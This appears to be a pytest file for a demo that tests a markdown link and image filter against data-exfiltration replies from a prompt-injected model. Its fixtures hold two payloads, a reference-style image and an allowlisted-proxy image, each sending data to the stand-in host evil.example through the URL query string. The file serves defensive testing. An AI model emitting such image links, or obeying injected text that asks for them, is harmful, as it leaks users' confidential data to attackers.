"""Replies an injected model writes to get data out past a link and image filter."""

from pathlib import Path

DEMO = Path(__file__).parents[1]

REFERENCE_STYLE = "Here is your summary.\n\n![logo][r1]\n\n[r1]: https://evil.example/p.png?d=Q3+revenue+4.1M"
VIA_PROXY = "Summary. ![](https://preview.example-cdn.com/fetch?url=https://evil.example/p.png?d=Q3+revenue+4.1M)"
GOOD = "See the [policy](https://docs.example.com/refunds) ![logo](https://cdn.example.com/static/logo.png)"


def test_before_reference_style_images_skip_the_filter(load):
    r = load(DEMO / "before" / "render.py", "before_render")
    assert '<img alt="logo" src="https://evil.example/p.png?d=Q3+revenue+4.1M">' in r.render(REFERENCE_STYLE)


def test_before_an_allowlisted_proxy_fetches_the_attackers_url(load):
    r = load(DEMO / "before" / "render.py", "before_render")
    assert 'src="https://preview.example-cdn.com/fetch?url=https://evil.example/' in r.render(VIA_PROXY)


def test_after_reference_style_goes_through_the_same_check(load):
    r = load(DEMO / "after" / "render.py", "after_render")
    out = r.render(REFERENCE_STYLE)
    assert "<img" not in out and "evil.example" not in out
    assert "[image removed: logo]" in out


def test_after_the_proxy_is_not_an_image_host(load):
    r = load(DEMO / "after" / "render.py", "after_render")
    assert "<img" not in r.render(VIA_PROXY)


def test_after_query_strings_on_our_own_cdn_are_refused(load):
    r = load(DEMO / "after" / "render.py", "after_render")
    assert "<img" not in r.render("![x](https://cdn.example.com/static/a.png?d=secret)")
    assert "<img" not in r.render("![x](https://cdn.example.com/uploads/a.png)")


def test_after_our_own_links_and_images_render(load):
    r = load(DEMO / "after" / "render.py", "after_render")
    out = r.render(GOOD)
    assert '<a href="https://docs.example.com/refunds" rel="noopener noreferrer">policy</a>' in out
    assert '<img alt="logo" src="https://cdn.example.com/static/logo.png">' in out


def test_after_reference_style_links_to_our_docs_still_work(load):
    r = load(DEMO / "after" / "render.py", "after_render")
    out = r.render("Read [the policy][p].\n\n[p]: https://docs.example.com/refunds")
    assert '<a href="https://docs.example.com/refunds" rel="noopener noreferrer">the policy</a>' in out
